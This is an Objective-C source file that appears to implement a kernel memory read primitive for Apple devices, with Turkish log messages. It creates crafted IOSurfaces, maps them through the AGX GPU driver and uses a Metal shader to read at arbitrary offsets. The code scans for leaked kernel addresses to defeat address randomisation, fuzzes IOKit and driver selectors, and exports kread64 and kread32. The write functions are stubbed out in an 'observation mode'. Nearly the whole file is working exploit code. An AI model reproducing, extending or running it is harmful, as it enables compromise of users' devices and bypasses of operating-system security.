#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurfaceRef.h>
#import <Metal/Metal.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>
#include <stdarg.h>
#include <string.h>
#include "kernel_rw.h"
#include "PanicPrevention.h"

static io_connect_t gConn = 0;
static io_connect_t gAgxConn = 0;
static uint32_t gCtrlSid = 0;
static uint32_t gF1Sid = 0;
static IOSurfaceRef gSurf = NULL;
static id<MTLDevice> gDev = nil;
static id<MTLCommandQueue> gQueue = nil;
static id<MTLBuffer> gF1Buf = nil;
static id<MTLBuffer> gScratchOutBuf = nil;
static id<MTLComputePipelineState> gRd64Pso = nil;

static uint64_t gAgxVa = 0;
static uint64_t gRawGpuVa = 0;
static uint64_t gAgxSpan = 0;

static const krw_provider_t *gCustomProvider = NULL;
static krw_log_callback_t gKrwLogCb = NULL;
static uint64_t gKernelBase = 0;
static uint64_t gKernelSlide = 0;

void krw_register_provider(const krw_provider_t *provider) {
    gCustomProvider = provider;
}

void krw_set_log_callback(krw_log_callback_t cb) {
    gKrwLogCb = cb;
}

static void observer_log(NSString *fmt, ...) {
    if (!fmt) return;
    va_list args;
    va_start(args, fmt);
    NSString *msg = [[NSString alloc] initWithFormat:fmt arguments:args];
    va_end(args);

    NSLog(@"[ObserverKRW] %@", msg);
    krw_log_callback_t cb = gKrwLogCb;
    if (cb) {
        NSString *tagged = [NSString stringWithFormat:@"[ObserverKRW] %@", msg];
        cb(tagged.UTF8String);
    }
}

uint64_t krw_get_kernel_base(void) {
    return gKernelBase;
}

uint64_t krw_get_kernel_slide(void) {
    return gKernelSlide;
}

uint64_t krw_get_agx_va(void) {
    return (gRawGpuVa != 0) ? gRawGpuVa : gAgxVa;
}

uint64_t krw_get_agx_span(void) {
    return gAgxSpan;
}

static bool verify_kernel_va_range(uint64_t va) {
    return (va >= 0xFFFFFF8000000000ULL && (va & 0x7ULL) == 0);
}

static NSString *normal_xml(void) {
    return @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
           "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
           "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
           "<plist version=\"1.0\"><dict>"
           "<key>IOSurfaceWidth</key><integer>64</integer>"
           "<key>IOSurfaceHeight</key><integer>64</integer>"
           "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
           "</dict></plist>\n";
}

static NSString *build_custom_surface_xml(int width,
                                          int height,
                                          int bpe,
                                          uint32_t pixFmt,
                                          int slices,
                                          int bpr,
                                          int planeSz,
                                          int allocSz,
                                          BOOL globalFlag) {
    NSString *globalXml = globalFlag ? @"<key>IOSurfaceIsGlobal</key><true/>" : @"";
    return [NSString stringWithFormat:
           @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
           "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
           "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
           "<plist version=\"1.0\"><dict>%@"
           "<key>IOSurfaceWidth</key><integer>%d</integer>"
           "<key>IOSurfaceHeight</key><integer>%d</integer>"
           "<key>IOSurfaceBytesPerElement</key><integer>%d</integer>"
           "<key>IOSurfacePixelFormat</key><integer>%u</integer>"
           "<key>IOSurfaceAllocSize</key><integer>%d</integer>"
           "<key>IOSurfaceSliceCount</key><integer>%d</integer>"
           "<key>IOSurfacePlaneInfo</key><array><dict>"
           "<key>IOSurfacePlaneWidth</key><integer>%d</integer>"
           "<key>IOSurfacePlaneHeight</key><integer>%d</integer>"
           "<key>IOSurfacePlaneBytesPerElement</key><integer>%d</integer>"
           "<key>IOSurfacePlaneBytesPerRow</key><integer>%d</integer>"
           "<key>IOSurfacePlaneSize</key><integer>%d</integer>"
           "</dict></array></dict></plist>\n",
           globalXml, width, height, bpe, pixFmt, allocSz, slices,
           width, height, bpe, bpr, planeSz];
}

static uint32_t create_surface(io_connect_t conn, NSString *xml, kern_return_t *out_kr) {
    const char *xc = xml.UTF8String;
    size_t xlen = xc ? strlen(xc) + 1 : 0;
    if (!xc || xlen > 0x1000) return 0;

    uint64_t sc[1] = {0};
    uint8_t *info = calloc(1, 0xc68);
    if (!info) return 0;
    size_t isz = 0xc68;

    kern_return_t kr = IOConnectCallMethod(conn, 0, sc, 1, xc, xlen,
                                           NULL, NULL, info, &isz);
    if (out_kr) *out_kr = kr;
    uint32_t sid = (kr == KERN_SUCCESS && isz >= 0x1c) ? *(uint32_t *)(info + 0x18) : 0;
    free(info);
    return sid;
}

static io_service_t find_agx_service(const char **out_name) {
    const char *candidates[] = {
        "AGXAcceleratorG14",
        "AGXAcceleratorG14P",
        "AGXAcceleratorG15",
        "AGXAccelerator",
        "IOAccelerator"
    };
    for (size_t i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
        io_service_t svc = IOServiceGetMatchingService(0, IOServiceMatching(candidates[i]));
        if (svc != 0) {
            if (out_name) *out_name = candidates[i];
            return svc;
        }
    }
    if (out_name) *out_name = "none";
    return 0;
}

static uint64_t agx_map_custom(uint32_t sid,
                               uint32_t openType,
                               uint32_t selector,
                               uint32_t opCode,
                               io_connect_t *out_ac,
                               uint64_t *out_span,
                               kern_return_t *out_kr) {
    if (out_ac) *out_ac = 0;
    if (out_span) *out_span = 0;
    if (out_kr) *out_kr = KERN_FAILURE;

    const char *svcName = "none";
    io_service_t agx = find_agx_service(&svcName);
    if (!agx) return 0;

    io_connect_t ac = 0;
    kern_return_t kr = IOServiceOpen(agx, mach_task_self(), openType, &ac);
    IOObjectRelease(agx);
    if (kr != KERN_SUCCESS) {
        if (out_kr) *out_kr = kr;
        return 0;
    }

    uint8_t *in = calloc(1, 0x100);
    uint8_t *out_buf = calloc(1, 0x1000);
    if (!in || !out_buf) {
        free(in);
        free(out_buf);
        IOServiceClose(ac);
        return 0;
    }

    *(uint32_t *)(in + 0x00) = opCode;
    *(uint32_t *)(in + 0x38) = sid;

    size_t osz = 0x1000;
    kr = IOConnectCallMethod(ac, selector, NULL, 0, in, 0x100, NULL, NULL, out_buf, &osz);
    uint64_t ga = *(uint64_t *)(out_buf + 0x00);
    uint64_t sp = *(uint64_t *)(out_buf + 0x28);

    free(in);
    free(out_buf);

    if (out_kr) *out_kr = kr;
    if (out_span) *out_span = sp;

    if (kr != KERN_SUCCESS || ga == 0) {
        IOServiceClose(ac);
        return 0;
    }

    if (out_ac) *out_ac = ac;
    return ga;
}

static bool create_read_pipeline(void) {
    if (!gDev) return false;

    NSString *src =
        @"#include <metal_stdlib>\n"
        "using namespace metal;\n"
        "kernel void rd64(device ulong *buf [[buffer(0)]],\n"
        "                 device ulong *out [[buffer(1)]],\n"
        "                 constant long &delta [[buffer(2)]]) {\n"
        "  out[0] = buf[delta / 8];\n"
        "}\n";

    NSError *err = nil;
    id<MTLLibrary> lib = [gDev newLibraryWithSource:src options:nil error:&err];
    if (!lib) {
        observer_log(@"Metal library hatası: %@", err);
        return false;
    }

    id<MTLFunction> rd64Func = [lib newFunctionWithName:@"rd64"];
    if (!rd64Func) return false;

    gRd64Pso = [gDev newComputePipelineStateWithFunction:rd64Func error:&err];
    if (!gRd64Pso) return false;

    gScratchOutBuf = [gDev newBufferWithLength:16 options:MTLResourceStorageModeShared];
    return (gScratchOutBuf != nil);
}

static uint64_t raw_gpu_read64_on_buf(id<MTLBuffer> buf, int64_t delta, bool *out_ok) {
    if (out_ok) *out_ok = false;
    if (!buf || !gRd64Pso || !gQueue || !gScratchOutBuf) return 0;

    @autoreleasepool {
        id<MTLCommandBuffer> cb = [gQueue commandBuffer];
        id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];

        [enc setComputePipelineState:gRd64Pso];
        [enc setBuffer:buf offset:0 atIndex:0];
        [enc setBuffer:gScratchOutBuf offset:0 atIndex:1];
        [enc setBytes:&delta length:sizeof(delta) atIndex:2];
        [enc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
        [enc endEncoding];

        [cb commit];
        [cb waitUntilCompleted];

        if (cb.status == MTLCommandBufferStatusError || !gScratchOutBuf.contents) {
            return 0;
        }

        uint64_t value = 0;
        memcpy(&value, gScratchOutBuf.contents, sizeof(value));
        if (out_ok) *out_ok = true;
        return value;
    }
}

static void scan_wide_deltas(id<MTLBuffer> buf,
                             size_t alloc,
                             const char *tag,
                             uint64_t gpuVa,
                             uint64_t *outKva) {
    int64_t safeEnd = (int64_t)(alloc & ~0x7ULL);
    if (safeEnd <= 0) return;

    struct {
        int64_t start;
        int64_t end;
        int64_t step;
        const char *name;
    } windows[] = {
        { 0x00000, safeEnd < 0x10000 ? safeEnd : 0x10000, 0x80,  "w_00_10k" },
        { 0x18000, safeEnd < 0x180c0 ? safeEnd : 0x180c0, 0x8,   "w_18k_ex" },
        { 0x37fe0, safeEnd < 0x38040 ? safeEnd : 0x38040, 0x8,   "w_38k_ex" },
        { 0x38040, safeEnd,                              0x200, "w_38k_hi" },
    };

    for (size_t w = 0; w < sizeof(windows) / sizeof(windows[0]); w++) {
        if (windows[w].start >= windows[w].end) continue;
        uint64_t nz = 0;
        for (int64_t d = windows[w].start; d < windows[w].end; d += windows[w].step) {
            bool ok = false;
            uint64_t val = raw_gpu_read64_on_buf(buf, d, &ok);
            if (!ok) break;

            if (val != 0) {
                nz++;
                if (nz <= 8) {
                    observer_log(@"[%s:%s] NZ d=0x%llx val=0x%llx lo=0x%x hi=0x%x",
                                 tag, windows[w].name, (uint64_t)d, val,
                                 (uint32_t)(val & 0xFFFFFFFFULL),
                                 (uint32_t)(val >> 32));
                }
            }

            uint64_t untagged = val | 0xFFFF000000000000ULL;
            if (outKva && *outKva == 0 &&
                (val & 0xFF00000000000000ULL) != 0 &&
                (untagged >= 0xFFFFFFE000000000ULL) &&
                (untagged < 0xFFFFFFFFFFFF0000ULL) &&
                ((untagged & 0x7ULL) == 0)) {
                uint64_t cand = untagged - (uint64_t)d;
                observer_log(@"[%s:%s] KVA ADAYI! d=0x%llx val=0x%llx base=0x%llx (gpuVa=0x%llx)",
                             tag, windows[w].name, (uint64_t)d, val, cand, gpuVa);
                *outKva = cand;
            }
        }
        if (nz > 0) {
            observer_log(@"[%s:%s] bitti nz=%llu", tag, windows[w].name, nz);
        }
    }
}

/* Tüm olası giriş kapılarını yokla */
static void probe_all_entry_gates(io_connect_t surfConn, uint32_t sid) {
    /* 1) IOSurfaceRoot seçicileri 1..24 */
    uint32_t surfHits = 0;
    for (uint32_t s = 1; s <= 24; s++) {
        uint64_t inSc[2] = { (uint64_t)sid, 1 };
        uint64_t outSc[4] = { 0 };
        uint32_t outScCnt = 4;
        uint8_t inSt[0x40] = { 0 };
        uint8_t outSt[0x80] = { 0 };
        size_t outStSz = sizeof(outSt);

        *(uint32_t *)(inSt + 0x00) = sid;
        kern_return_t kr = IOConnectCallMethod(surfConn, s, inSc, 2, inSt, sizeof(inSt),
                                               outSc, &outScCnt, outSt, &outStSz);
        if (kr != kIOReturnUnsupported && kr != kIOReturnBadArgument) {
            surfHits++;
            if (surfHits <= 10) {
                observer_log(@"[Gate/Surf] sel=%u kr=0x%x sc0=0x%llx o0=0x%llx",
                             s, kr, outSc[0], *(uint64_t *)(outSt + 0x00));
            }
        }
    }

    /* 2) AGX istemci tipleri (0..5) ve seçiciler (0..24) */
    const char *svcName = "none";
    for (uint32_t openType = 0; openType <= 5; openType++) {
        io_service_t agx = find_agx_service(&svcName);
        if (!agx) break;

        io_connect_t ac = 0;
        kern_return_t openKr = IOServiceOpen(agx, mach_task_self(), openType, &ac);
        IOObjectRelease(agx);
        if (openKr != KERN_SUCCESS || ac == 0) continue;

        uint32_t hits = 0;
        for (uint32_t sel = 0; sel <= 24; sel++) {
            uint8_t in[0x100] = { 0 };
            uint8_t out[0x200] = { 0 };
            *(uint32_t *)(in + 0x00) = 0x82;
            *(uint32_t *)(in + 0x38) = sid;

            uint64_t inSc[2] = { (uint64_t)sid, 0 };
            uint64_t outSc[4] = { 0 };
            uint32_t outScCnt = 4;
            size_t outSz = sizeof(out);

            kern_return_t kr = IOConnectCallMethod(ac, sel, inSc, 2, in, sizeof(in),
                                                   outSc, &outScCnt, out, &outSz);
            if (kr != kIOReturnUnsupported && kr != kIOReturnBadArgument) {
                hits++;
                if (hits <= 8) {
                    observer_log(@"[Gate/AGX] svc=%s t=%u sel=%u kr=0x%x sc0=0x%llx o0=0x%llx",
                                 svcName, openType, sel, kr, outSc[0], *(uint64_t *)(out + 0x00));
                }
            }
        }
        IOServiceClose(ac);
    }

    /* 3) AGX sel=8 kritik opCode taraması (0x00..0xff) */
    uint32_t opHits = 0;
    for (uint32_t op = 0x00; op <= 0xff; op++) {
        if (op == 0x82) continue;
        io_connect_t ac = 0;
        uint64_t sp = 0;
        kern_return_t kr = KERN_FAILURE;
        uint64_t ga = agx_map_custom(sid, 1, 8, op, &ac, &sp, &kr);
        if (ac) IOServiceClose(ac);
        if (kr != kIOReturnUnsupported && kr != kIOReturnBadArgument && kr != kIOReturnNotPermitted) {
            opHits++;
            if (opHits <= 10) {
                observer_log(@"[Gate/AgxOpScan] op=0x%02x kr=0x%x ga=0x%llx sp=0x%llx",
                             op, kr, ga, sp);
            }
        }
    }

    /* 4) Diğer IOKit servisleri */
    const char *otherClasses[] = {
        "AppleJPEGDriver",
        "IOMobileFramebuffer",
        "IOMobileFramebufferAP",
        "IOSurfaceAccelerator",
        "AppleAVE2Driver",
        "AppleH11ANEInterface"
    };
    for (size_t i = 0; i < sizeof(otherClasses) / sizeof(otherClasses[0]); i++) {
        io_service_t s = IOServiceGetMatchingService(0, IOServiceMatching(otherClasses[i]));
        if (!s) continue;
        io_connect_t c = 0;
        kern_return_t okr = IOServiceOpen(s, mach_task_self(), 0, &c);
        IOObjectRelease(s);
        if (okr == KERN_SUCCESS && c != 0) {
            uint64_t inSc[1] = { (uint64_t)sid };
            uint64_t outSc[2] = { 0 };
            uint32_t outScCnt = 2;
            kern_return_t kr0 = IOConnectCallMethod(c, 0, inSc, 1, &sid, sizeof(sid),
                                                    outSc, &outScCnt, NULL, NULL);
            observer_log(@"[Gate/IOKit] cls=%s open=ok sel0_kr=0x%x sc0=0x%llx",
                         otherClasses[i], kr0, outSc[0]);
            IOServiceClose(c);
        }
    }

    /* 5) Salt-okunur Mach bootstrap servis yoklaması */
    const char *machNames[] = {
        "com.apple.iohideventsystem",
        "com.apple.backboard.hid.services",
        "com.apple.mobilegestalt.xpc",
        "com.apple.cfprefsd.daemon",
        "com.apple.coreservices.appleevents",
        "com.apple.usernotifications.usernotificationservice"
    };
    for (size_t i = 0; i < sizeof(machNames) / sizeof(machNames[0]); i++) {
        mach_port_t mp = MACH_PORT_NULL;
        kern_return_t bkr = bootstrap_look_up(bootstrap_port, machNames[i], &mp);
        if (bkr == KERN_SUCCESS && mp != MACH_PORT_NULL) {
            observer_log(@"[Gate/Mach] name=%s port=0x%x", machNames[i], mp);
            mach_port_deallocate(mach_task_self(), mp);
        }
    }
}

int krw_init(void) {
    if (gKernelBase != 0 && verify_kernel_va_range(gKernelBase)) return KRW_SUCCESS;

    if (gCustomProvider != NULL && gCustomProvider->init != NULL) {
        observer_log(@"Özel krw_provider aktif; provider->init çağrılıyor.");
        uint64_t kbase = 0;
        uint64_t kslide = 0;
        int ret = gCustomProvider->init(&kbase, &kslide);
        if (ret != KRW_SUCCESS) return ret;
        if (!verify_kernel_va_range(kbase)) {
            if (gCustomProvider->cleanup) gCustomProvider->cleanup();
            return KRW_ERR_NO_KVA_LEAK;
        }
        gKernelBase = kbase;
        gKernelSlide = kslide;
        gAgxVa = kbase;
        return KRW_SUCCESS;
    }

    io_service_t svc = IOServiceGetMatchingService(0, IOServiceMatching("IOSurfaceRoot"));
    if (!svc) {
        observer_log(@"IOSurfaceRoot servisi bulunamadı.");
        return KRW_ERR_SERVICE_NOT_FOUND;
    }

    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &gConn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) {
        observer_log(@"IOSurfaceRoot IOServiceOpen başarısız: kr=0x%x", kr);
        return KRW_ERR_OPEN_FAILED;
    }

    kern_return_t surfKr = KERN_SUCCESS;
    gCtrlSid = create_surface(gConn, normal_xml(), &surfKr);
    observer_log(@"Kontrol yüzey sid=%u kr=0x%x", gCtrlSid, surfKr);
    if (!gCtrlSid) {
        return KRW_ERR_SURFACE_CREATE;
    }

    gDev = MTLCreateSystemDefaultDevice();
    gQueue = [gDev newCommandQueue];
    if (!gDev || !gQueue || !create_read_pipeline()) {
        observer_log(@"Metal pipeline/device oluşturulamadı.");
        return KRW_ERR_METAL;
    }

    const struct {
        const char *tag;
        int w, h, bpe;
        uint32_t fmt;
        int sl, bpr, psz, alloc;
        BOOL global;
    } variants[] = {
        { "V1_base64",  64,  64, 4, 1111970369U, 4, 256, 16384, 0x10000, NO  },
        { "V2_global",  64,  64, 4, 1111970369U, 4, 256, 16384, 0x10000, YES },
        { "V3_bpe8",    64,  64, 8, 1111970369U, 4, 512, 32768, 0x20000, NO  },
        { "V4_big1m",  256, 256, 4, 1111970369U, 4, 1024, 262144, 0x100000, NO },
    };

    uint64_t observedKva = 0;

    for (size_t i = 0; i < sizeof(variants) / sizeof(variants[0]); i++) {
        NSString *xml = build_custom_surface_xml(variants[i].w,
                                                 variants[i].h,
                                                 variants[i].bpe,
                                                 variants[i].fmt,
                                                 variants[i].sl,
                                                 variants[i].bpr,
                                                 variants[i].psz,
                                                 variants[i].alloc,
                                                 variants[i].global);
        uint32_t sid = create_surface(gConn, xml, &surfKr);
        if (!sid) {
            observer_log(@"%s -> sid=0 kr=0x%x", variants[i].tag, surfKr);
            continue;
        }

        IOSurfaceRef surf = IOSurfaceLookup(sid);
        if (!surf) continue;

        void *base = IOSurfaceGetBaseAddress(surf);
        size_t alloc = IOSurfaceGetAllocSize(surf);
        id<MTLBuffer> buf = [gDev newBufferWithBytesNoCopy:base
                                                   length:alloc
                                                  options:MTLResourceStorageModeShared
                                              deallocator:nil];

        io_connect_t ac = 0;
        uint64_t span = 0;
        kern_return_t mapKr = KERN_FAILURE;
        uint64_t ga = agx_map_custom(sid, 1, 8, 0x82, &ac, &span, &mapKr);
        observer_log(@"%s sid=%u alloc=0x%zx -> ga=0x%llx span=0x%llx mapKr=0x%x",
                     variants[i].tag, sid, alloc, ga, span, mapKr);

        if (ga != 0 && ac != 0 && buf != nil) {
            scan_wide_deltas(buf, alloc, variants[i].tag, ga, &observedKva);
            if (i == 0) {
                probe_all_entry_gates(gConn, sid);
            }
        }

        if (gSurf) CFRelease(gSurf);
        if (gAgxConn) IOServiceClose(gAgxConn);
        gSurf = surf;
        gF1Sid = sid;
        gF1Buf = buf;
        gAgxConn = ac;
        gRawGpuVa = ga;
        gAgxSpan = span;
        gAgxVa = ga;

        if (verify_kernel_va_range(observedKva)) {
            gKernelBase = observedKva;
            gAgxVa = observedKva;
            return KRW_SUCCESS;
        }
    }

    return KRW_ERR_NO_KVA_LEAK;
}

uint64_t kread64(uint64_t kaddr) {
    if (gCustomProvider != NULL && gCustomProvider->kread64 != NULL) {
        if (!pp_validate_kernel_address(kaddr)) return 0;
        if (!pp_acquire_execution_lock()) return 0;
        uint64_t val = gCustomProvider->kread64(kaddr);
        pp_release_execution_lock();
        return val;
    }

    if (!gF1Buf || !gRd64Pso || !gQueue) return 0;
    if (!pp_validate_kernel_address(kaddr)) return 0;
    if (!pp_acquire_execution_lock()) return 0;

    int64_t delta = (int64_t)(kaddr - gAgxVa);
    bool ok = false;
    uint64_t value = raw_gpu_read64_on_buf(gF1Buf, delta, &ok);

    pp_release_execution_lock();
    return ok ? value : 0;
}

bool kwrite64(uint64_t kaddr, uint64_t value) {
    (void)kaddr;
    (void)value;
    observer_log(@"Gözlem modunda kwrite64 engellendi.");
    return false;
}

uint32_t kread32(uint64_t kaddr) {
    uint64_t aligned = kaddr & ~0x7ULL;
    uint64_t val64 = kread64(aligned);
    return (kaddr & 0x4ULL) ? (uint32_t)(val64 >> 32) : (uint32_t)(val64 & 0xFFFFFFFFULL);
}

bool kwrite32(uint64_t kaddr, uint32_t value) {
    (void)kaddr;
    (void)value;
    observer_log(@"Gözlem modunda kwrite32 engellendi.");
    return false;
}

void krw_cleanup(void) {
    if (gCustomProvider != NULL && gCustomProvider->cleanup != NULL) {
        gCustomProvider->cleanup();
    }

    if (gSurf) {
        CFRelease(gSurf);
        gSurf = NULL;
    }
    gScratchOutBuf = nil;
    gF1Buf = nil;
    gRd64Pso = nil;
    gQueue = nil;
    gDev = nil;

    if (gAgxConn) {
        IOServiceClose(gAgxConn);
        gAgxConn = 0;
    }
    if (gConn) {
        IOServiceClose(gConn);
        gConn = 0;
    }
    gCtrlSid = 0;
    gF1Sid = 0;
    gAgxVa = 0;
    gRawGpuVa = 0;
    gAgxSpan = 0;
    gKernelBase = 0;
    gKernelSlide = 0;
}
